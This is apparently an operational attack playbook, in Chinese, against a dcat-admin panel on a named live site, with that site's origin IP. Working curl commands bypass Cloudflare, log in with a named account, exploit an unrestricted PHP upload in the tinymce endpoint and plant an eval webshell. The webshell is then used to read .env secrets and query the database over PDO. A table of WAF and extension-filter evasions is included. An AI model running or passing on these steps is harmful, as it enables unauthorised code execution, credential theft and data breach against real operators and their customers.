# dcat-admin /houtai/dcat-api/tinymce/upload 任意扩展名上传 → PHP 执行

## 0. 适用面判定
- 后台是 dcat-admin（Laravel 脚手架），登录页 `/houtai/auth/login` 返回含 `name="_token" value="<32位>"` 的表单。
- dcat-api 上传接口在 `/houtai/dcat-api/` 前缀下，签名调用，仅校验登录态。
- 站点 web 根是 `public/`，`/uploads` 静态可读，且 nginx 把 `.php` 交 php-fpm（宝塔默认站点常见配置）。

## 1. 源站直连（Cloudflare 前置时）
```bash
# 本机有系统代理必须 --noproxy '*'，否则拿到的可能是 CF 边缘的假响应
ORIGIN=104.223.121.13
HOST=www.faka88.shop

curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  --resolve "$HOST:443:$ORIGIN" "https://$HOST/houtai/auth/login"
# 判据：200 且是后台登录页（不是 CF 错误页 / 默认 vhost 页）
```

## 2. 取 CSRF token
```bash
TOKEN=$(curl -sk --noproxy '*' -c jar.txt \
  --resolve "$HOST:443:$ORIGIN" "https://$HOST/houtai/auth/login" \
  | grep -oP 'name="_token"\s+value="\K[0-9a-zA-Z]+' | head -1)
echo "$TOKEN"
```

## 3. 登录，拿后台会话
```bash
curl -sk --noproxy '*' -b jar.txt -c jar.txt \
  --resolve "$HOST:443:$ORIGIN" \
  -X POST "https://$HOST/houtai/auth/login" \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode "username=daili" \
  --data-urlencode "password=<REDACTED>" \
  --data-urlencode "remember=0"
# 成功：200 {"status":true,"data":{"message":"登录成功 !"}}
# Set-Cookie 里的会话名不一定是 laravel_session，本例是 x_session，按实际抓
```

## 4. 上传 PHP（无扩展名白名单）
```bash
# 测试用效果文件
cat > p.php <<'EOF'
<?php echo "PWN:".md5(12496); ?>
EOF

# 登录后重新取一次 token（同一会话）
TOKEN=$(curl -sk --noproxy '*' -b jar.txt --resolve "$HOST:443:$ORIGIN" \
  "https://$HOST/houtai/dcat-api/tinymce/upload" -o /dev/null -D - | true)

curl -sk --noproxy '*' -b jar.txt \
  --resolve "$HOST:443:$ORIGIN" \
  -X POST "https://$HOST/houtai/dcat-api/tinymce/upload?dir=tinymce%2Fimages" \
  -H "X-CSRF-TOKEN: $TOKEN" \
  -F "file=@p.php;type=application/x-php" \
  -F "_token=$TOKEN"
# 成功：200 {"location":"/uploads/tinymce/images/<40位hex>.php"}
# 落盘名是随机 hash，与原文件名无关；每次上传都换，记下 location
```

## 5. 触发执行（零 Cookie）
```bash
curl -sk --noproxy '*' "https://$HOST/uploads/tinymce/images/<40hex>.php"
# 判据：返回 "PWN:631ceaa1abe4dcc8659f7477bbe1f4bf"（md5(12496) 的计算结果）
#   = PHP 被解析执行
# 原样返回 <?php ... ?> = 静态托管，没接 fastcgi，此路不通
# 404 = vhost 不匹配（直打 IP 没带 Host）或落点不在 web 根
```

## 6. 落一句话马 + 读 .env + 连库
```bash
cat > sh.php <<'EOF'
<?php @eval($_POST["k"]); ?>
EOF
# 上传同 §4，拿到 /uploads/tinymce/images/<hex>.php

curl -sk --noproxy '*' -X POST "https://$HOST/uploads/tinymce/images/<hex>.php" \
  --data-urlencode 'k=echo md5("shellok");'
# 回 34b3705b0c59c1f616dc7e0d38ba0228 → eval 通道可用

# 读 Laravel .env（宝塔站点路径一般是 /www/wwwroot/<site>/.env）
curl -sk --noproxy '*' -X POST "https://$HOST/uploads/tinymce/images/<hex>.php" \
  --data-urlencode 'k=echo file_get_contents("/www/wwwroot/<site>/.env");'
# 期望拿到 APP_KEY=base64:<REDACTED>、DB_HOST/DB_PORT/DB_DATABASE/DB_USERNAME/DB_PASSWORD
# DB_HOST 常常是另一台公网 MySQL，PHP 机上能通即可 PDO 直连，不必落 shell

# PDO 列库表
curl -sk --noproxy '*' -X POST "https://$HOST/uploads/tinymce/images/<hex>.php" \
  --data-urlencode 'k=$p=new PDO("mysql:host=<DB_HOST>;dbname=<DB>", "<DB_USER>", "<DB_PASS>"); foreach($p->query("show tables") as $r){echo $r[0],"\n";}'
```

## 7. 失败排查表
| 现象 | 原因 | 处理 |
|---|---|---|
| 302 回登录页 / 200 但 status=false | 会话失效或 CSRF 不对 | `_token` 与 `X-CSRF-TOKEN` 都要带，且来自当前会话；先重新 GET 登录页刷新 |
| 419 Page Expired | CSRF 缺失 | 同上 |
| 上传回 200 但 location 后缀被改 | 网关层有扩展名过滤 | 试 .phtml/.phar/.php5，或改 Content-Type 为 image/png 再试 |
| GET 返回源码文本 | 该目录是纯静态托管 | 换落点前缀（另一 vhost / 另一 uploads 目录）或此路判死 |
| GET 404 | 直打源站 IP 没带 Host；或落点不在 web 根 | 补 `Host:` / 走业务域名，对比有无 Host 的回显差异 |
| 接口 500 Server Error | 该上传点未启用/依赖缺失 | 本例 `/houtai/dcat-api/form/upload`、`/houtai/dcat-api/editor-md/upload` 均 500，tinymce 是唯一可用点；三个都枚举一遍再判断 |
| 回读被 WAF 拦 | CF 规则命中 .php 直链 | 直连源站 IP + Host；或上传 .phtml 等变体 |

## 8. 影响面
上传点只校验登录态不校验扩展名，等于把「后台任意账号」升级为「web 用户代码执行」；再叠加 `.env` 明文（APP_KEY 可伪造 Laravel 加密 cookie / DB 凭据可直连业务库），从后台弱口令一步到全量业务数据。同类站点的通用结论：遇到 /houtai 前缀的 dcat-admin，先枚举三个 dcat-api 上传点，再看 /uploads 是否被 fastcgi 覆盖。